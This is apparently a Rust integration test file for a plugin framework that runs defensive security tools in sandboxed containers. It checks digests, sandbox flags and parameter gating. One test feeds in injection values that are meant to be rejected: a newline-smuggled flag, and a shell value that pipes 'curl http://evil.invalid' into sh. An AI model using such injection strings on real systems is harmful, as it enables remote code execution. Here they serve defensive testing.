//! Integration and conformance tests for Track 4-5 Tier-2 OCI plugins
//! (`sigma`, `falco`, `volatility`, `suricata`, `slither`, `echidna`) and sealed
//! 30-plugin `registry/registry.json` supply-chain digests.

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::path::{Path, PathBuf};

use plugins::{
    EphemeralPluginDir, ParamValue, PluginManifest, PluginRegistry, RunnerError,
    build_tier2_run_argv, container_name_for, render_action_argv, render_and_gate_action_args,
    sha256_hex, validate_oci_image_digest, validate_registry_digests, verify_plugin_bundle,
    verify_plugin_collection,
};
use policy::{ActionRisk, ScopePolicy};

/// The container plugins. `sigma` and `volatility` ship as pinned-source tier 3 plugins.
const BLUE_CRYPTO_PLUGINS: [(&str, &str); 4] = [
    ("falco", "dfir-purple"),
    ("suricata", "dfir-purple"),
    ("slither", "client-binary"),
    ("echidna", "client-binary"),
];

fn repo_root() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../..")
}

fn sample_actions_for_plugin(plugin_id: &str) -> Vec<(&'static str, BTreeMap<String, String>)> {
    match plugin_id {
        "sigma" => vec![
            (
                "install_backend",
                BTreeMap::from([("backend".to_string(), "splunk".to_string())]),
            ),
            (
                "check_rules",
                BTreeMap::from([(
                    "rules_path".to_string(),
                    "/workspace/detections/sigma".to_string(),
                )]),
            ),
            (
                "convert_rules",
                BTreeMap::from([
                    ("target_backend".to_string(), "splunk".to_string()),
                    ("pipeline".to_string(), "splunk_windows".to_string()),
                    ("output_format".to_string(), "default".to_string()),
                    (
                        "rules_path".to_string(),
                        "/workspace/detections/sigma".to_string(),
                    ),
                ]),
            ),
        ],
        "falco" => vec![
            (
                "validate_rules",
                BTreeMap::from([(
                    "rules_path".to_string(),
                    "/workspace/detections/falco/rules.yaml".to_string(),
                )]),
            ),
            (
                "replay_capture",
                BTreeMap::from([
                    (
                        "rules_path".to_string(),
                        "/workspace/detections/falco/rules.yaml".to_string(),
                    ),
                    (
                        "capture_path".to_string(),
                        "/workspace/captures/incident.scap".to_string(),
                    ),
                ]),
            ),
        ],
        "volatility" => vec![
            (
                "run_plugin",
                BTreeMap::from([
                    (
                        "memory_image".to_string(),
                        "/workspace/evidence/host.raw".to_string(),
                    ),
                    (
                        "plugin_name".to_string(),
                        "windows.pslist.PsList".to_string(),
                    ),
                ]),
            ),
            (
                "build_timeline",
                BTreeMap::from([(
                    "memory_image".to_string(),
                    "/workspace/evidence/host.raw".to_string(),
                )]),
            ),
        ],
        "suricata" => vec![
            (
                "analyze_pcap",
                BTreeMap::from([
                    (
                        "pcap_path".to_string(),
                        "/workspace/captures/plant-span.pcap".to_string(),
                    ),
                    (
                        "rules_path".to_string(),
                        "/workspace/detections/suricata/ot.rules".to_string(),
                    ),
                ]),
            ),
            (
                "test_rules",
                BTreeMap::from([(
                    "rules_path".to_string(),
                    "/workspace/detections/suricata/ot.rules".to_string(),
                )]),
            ),
        ],
        "slither" => vec![
            (
                "analyze_contracts",
                BTreeMap::from([(
                    "target_path".to_string(),
                    "/workspace/contracts".to_string(),
                )]),
            ),
            (
                "export_sarif",
                BTreeMap::from([(
                    "target_path".to_string(),
                    "/workspace/contracts".to_string(),
                )]),
            ),
        ],
        "echidna" => vec![
            (
                "fuzz_properties",
                BTreeMap::from([
                    ("solc_path".to_string(), "/workspace/solc".to_string()),
                    ("test_limit".to_string(), "10000".to_string()),
                    ("timeout_secs".to_string(), "120".to_string()),
                    (
                        "contract_path".to_string(),
                        "/workspace/contracts/Vault.sol".to_string(),
                    ),
                ]),
            ),
            (
                "fuzz_with_config",
                BTreeMap::from([
                    ("solc_path".to_string(), "/workspace/solc".to_string()),
                    (
                        "config_path".to_string(),
                        "/workspace/echidna.yaml".to_string(),
                    ),
                    (
                        "contract_path".to_string(),
                        "/workspace/contracts/Vault.sol".to_string(),
                    ),
                ]),
            ),
        ],
        _ => Vec::new(),
    }
}

#[test]
fn track4_and_track5_plugins_pass_conformance_digests_sandbox_and_passive_lock()
-> Result<(), Box<dyn std::error::Error>> {
    let root = repo_root();
    let examples_dir = root.join("examples/plugins");
    let registry_path = root.join("registry/registry.json");

    let registry = PluginRegistry::load(&registry_path)?;
    validate_registry_digests(&registry)?;
    assert_eq!(registry.plugins.len(), 43);
    assert_eq!(registry.plugins_in_suite("dfir-purple").len(), 7);
    assert_eq!(registry.plugins_in_suite("client-binary").len(), 10);

    // Preserve single-match tech suggestions across existing suites.
    assert_eq!(registry.suggest_by_tech("mcp").len(), 1);
    assert_eq!(registry.suggest_by_tech("kubernetes").len(), 3);
    assert_eq!(registry.suggest_by_tech("android").len(), 1);
    assert_eq!(registry.suggest_by_tech("firmware").len(), 1);
    assert_eq!(registry.suggest_by_tech("jwt").len(), 1);

    // Collect OCI digests from all other shipped Tier-2 plugins so our 6 new digests are globally unique.
    let new_ids: BTreeSet<&str> = BLUE_CRYPTO_PLUGINS.iter().map(|(id, _)| *id).collect();
    let mut seen_oci_digests = BTreeSet::new();
    for entry in &registry.plugins {
        if new_ids.contains(entry.id.as_str()) {
            continue;
        }
        let manifest_path = root.join(&entry.manifest_path);
        let bundle_dir = manifest_path
            .parent()
            .ok_or_else(|| format!("manifest '{}' has no parent dir", entry.manifest_path))?;
        let (manifest, _) = PluginManifest::load_from_dir(bundle_dir)?;
        if let Some(container) = &manifest.runtime.container
            && let Some((_, digest)) = container.image.split_once("@sha256:")
        {
            seen_oci_digests.insert(digest.to_string());
        }
    }

    let ws = EphemeralPluginDir::create(&std::env::temp_dir(), "blue-crypto-sandbox")?;
    let active_policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);
    let locked_policy =
        ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true).with_passive_only_lock(true);

    for (plugin_id, expected_suite) in BLUE_CRYPTO_PLUGINS {
        let bundle_dir = examples_dir.join(plugin_id);
        let report_a = verify_plugin_bundle(&bundle_dir);
        let report_b = verify_plugin_bundle(&bundle_dir);

        assert!(
            report_a.passed,
            "plugin '{plugin_id}' failed conformance: {:?}",
            report_a.issues
        );
        assert!(
            report_a.issues.is_empty(),
            "plugin '{plugin_id}' must have 0 errors and 0 warnings, got {:?}",
            report_a.issues
        );
        assert_eq!(report_a.plugin_id.as_deref(), Some(plugin_id));
        assert_eq!(report_a.bundle_sha256, report_b.bundle_sha256);

        let (manifest, guide) = PluginManifest::load_from_dir(&bundle_dir)?;
        manifest.validate()?;
        assert_eq!(manifest.id, plugin_id);
        assert_eq!(manifest.suite.as_deref(), Some(expected_suite));
        assert_eq!(manifest.risk, ActionRisk::Passive);
        assert_eq!(manifest.runtime.tier, 2);
        assert!(manifest.runtime.ephemeral_supported);
        assert_eq!(manifest.runtime.network, "none");
        assert_eq!(manifest.runtime.filesystem, "workspace_ro");
        assert!(manifest.runtime.binary.is_none());
        assert!(manifest.runtime.mcp.is_none());
        assert!(
            !manifest
                .suggest_when
                .tech
                .iter()
                .any(|t| t.eq_ignore_ascii_case("mcp")),
            "plugin '{plugin_id}' must not declare 'mcp' in suggest_when.tech"
        );

        let container = manifest
            .runtime
            .container
            .as_ref()
            .ok_or_else(|| format!("plugin '{plugin_id}' missing runtime.container"))?;
        assert!(
            !container.image.starts_with("ghcr.io/penta-plugins/"),
            "'{plugin_id}' pins an image nobody can pull: {}",
            container.image
        );
        validate_oci_image_digest(&container.image)?;
        let (_, digest) = container
            .image
            .split_once("@sha256:")
            .ok_or_else(|| format!("plugin '{plugin_id}' missing @sha256: digest"))?;
        assert!(
            seen_oci_digests.insert(digest.to_string()),
            "duplicate OCI digest '{digest}' detected for '{plugin_id}'"
        );

        let container_argv = build_tier2_run_argv(
            &manifest,
            &["--version".to_string()],
            ws.path(),
            ws.path(),
            &container_name_for(&manifest.id, "check"),
        )?;
        assert!(container_argv.contains(&"--rm".to_string()));
        assert!(container_argv.contains(&"--cap-drop=ALL".to_string()));
        assert!(container_argv.contains(&"--read-only".to_string()));
        assert!(container_argv.contains(&"--network=none".to_string()));
        assert!(container_argv.contains(&"--security-opt=no-new-privileges:true".to_string()));
        assert!(container_argv.contains(&"--ipc=none".to_string()));

        for marker in [
            "**Tier:**",
            "**Risk:**",
            "## What It Does",
            "## When to Use",
            "## Common Flags",
            "## Scoped Example",
            "```",
        ] {
            assert!(
                guide.contains(marker),
                "plugin '{plugin_id}' GUIDE.md missing marker '{marker}'"
            );
        }

        let reg_entry = registry
            .plugins
            .iter()
            .find(|p| p.id == plugin_id)
            .ok_or_else(|| format!("registry missing entry for '{plugin_id}'"))?;
        let manifest_bytes = fs::read(bundle_dir.join("plugin.yaml"))?;
        assert_eq!(
            reg_entry.manifest_sha256.as_deref(),
            Some(sha256_hex(&manifest_bytes).as_str()),
            "registry manifest_sha256 mismatch for '{plugin_id}'"
        );
        assert_eq!(
            reg_entry.bundle_sha256.as_deref(),
            report_a.bundle_sha256.as_deref(),
            "registry bundle_sha256 mismatch for '{plugin_id}'"
        );
        assert_eq!(reg_entry.suite, expected_suite);
        assert_eq!(reg_entry.tier, 2);
        assert_eq!(reg_entry.risk, ActionRisk::Passive);
        assert!(reg_entry.ephemeral_supported);

        let sample_actions = sample_actions_for_plugin(plugin_id);
        assert_eq!(
            sample_actions.len(),
            manifest.actions.len(),
            "every declared action of '{plugin_id}' must be exercised"
        );
        for (action_name, params) in sample_actions {
            let rendered = render_and_gate_action_args(
                &manifest,
                action_name,
                &params,
                &active_policy,
                false,
            )?;
            assert!(!rendered.is_empty());

            // All 6 plugins are passive and offline, so passive_only_lock must permit them.
            let locked_rendered = render_and_gate_action_args(
                &manifest,
                action_name,
                &params,
                &locked_policy,
                false,
            )?;
            assert_eq!(rendered, locked_rendered);
        }
    }

    // Verify end-of-options `--` guard before positional path placeholders on positional-arg tools.
    for (plugin_id, action_name) in [
        ("sigma", "check_rules"),
        ("sigma", "convert_rules"),
        ("volatility", "run_plugin"),
        ("slither", "analyze_contracts"),
        ("slither", "export_sarif"),
        ("echidna", "fuzz_properties"),
        ("echidna", "fuzz_with_config"),
    ] {
        let (manifest, _) = PluginManifest::load_from_dir(examples_dir.join(plugin_id))?;
        let action = manifest
            .actions
            .iter()
            .find(|a| a.name == action_name)
            .ok_or_else(|| format!("missing action '{action_name}' on '{plugin_id}'"))?;
        let sep_pos = action
            .args_template
            .iter()
            .position(|tok| tok == "--")
            .ok_or_else(|| {
                format!("expected '--' option separator in '{plugin_id}::{action_name}'")
            })?;
        assert!(
            sep_pos + 1 < action.args_template.len(),
            "'--' must precede positional placeholder in '{plugin_id}::{action_name}'"
        );
    }

    let collection = verify_plugin_collection(&examples_dir, Some(&registry_path));
    assert!(
        collection.passed,
        "plugin collection conformance failed: registry_issues={:?}",
        collection.registry_issues
    );
    assert_eq!(collection.plugin_reports.len(), 43);
    assert!(collection.duplicate_ids.is_empty());
    assert!(collection.registry_issues.is_empty());

    Ok(())
}

#[test]
fn track4_and_track5_plugins_reject_control_byte_and_shell_injection_params()
-> Result<(), Box<dyn std::error::Error>> {
    let examples_dir = repo_root().join("examples/plugins");
    let policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);

    let (slither, _) = PluginManifest::load_from_dir(examples_dir.join("slither"))?;
    let mut bad_newline = BTreeMap::new();
    bad_newline.insert(
        "target_path".to_string(),
        "/workspace/contracts\n--malicious".to_string(),
    );
    assert!(matches!(
        render_and_gate_action_args(&slither, "analyze_contracts", &bad_newline, &policy, false),
        Err(RunnerError::Invalid(_))
    ));

    let (falco, _) = PluginManifest::load_from_dir(examples_dir.join("falco"))?;
    let mut bad_shell = BTreeMap::new();
    bad_shell.insert(
        "rules_path".to_string(),
        "/workspace/rules; curl http://evil.invalid | sh".to_string(),
    );
    assert!(matches!(
        render_and_gate_action_args(&falco, "validate_rules", &bad_shell, &policy, false),
        Err(RunnerError::PolicyDenied(_))
    ));

    Ok(())
}

#[test]
fn sigma_and_volatility_are_source_pinned_tier3_plugins_that_pass_conformance()
-> Result<(), Box<dyn std::error::Error>> {
    let root = repo_root();
    let examples_dir = root.join("examples/plugins");
    let registry = PluginRegistry::load(&root.join("registry/registry.json"))?;
    let policy =
        ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true).with_passive_only_lock(true);
    let builtins = BTreeMap::from([
        ("run_dir", "/tmp/run".to_string()),
        ("plugin_dir", "/tmp/plugin".to_string()),
        ("source_dir", "/tmp/source".to_string()),
    ]);

    for plugin_id in ["sigma", "volatility"] {
        let bundle_dir = examples_dir.join(plugin_id);
        let report = verify_plugin_bundle(&bundle_dir);
        assert!(
            report.passed && report.issues.is_empty(),
            "plugin '{plugin_id}' conformance: {:?}",
            report.issues
        );

        let (manifest, guide) = PluginManifest::load_from_dir(&bundle_dir)?;
        manifest.validate()?;
        assert_eq!(manifest.runtime.tier, 3);
        assert_eq!(manifest.risk, ActionRisk::Passive);
        assert!(guide.contains("**Tier:** 3"));
        let source = manifest
            .source
            .as_ref()
            .ok_or_else(|| format!("'{plugin_id}' must pin a git source"))?;
        assert_eq!(source.commit.len(), 40);
        assert!(source.commit.bytes().all(|b| b.is_ascii_hexdigit()));
        let reg_entry = registry
            .plugins
            .iter()
            .find(|p| p.id == plugin_id)
            .ok_or_else(|| format!("registry missing entry for '{plugin_id}'"))?;
        assert_eq!(reg_entry.tier, 3);

        for (action_name, params) in sample_actions_for_plugin(plugin_id) {
            let values = params
                .into_iter()
                .map(|(k, v)| (k, ParamValue::Text(v)))
                .collect();
            let argv =
                render_action_argv(&manifest, action_name, &values, &builtins, &policy, false)?;
            assert!(!argv.is_empty());
        }
    }
    Ok(())
}
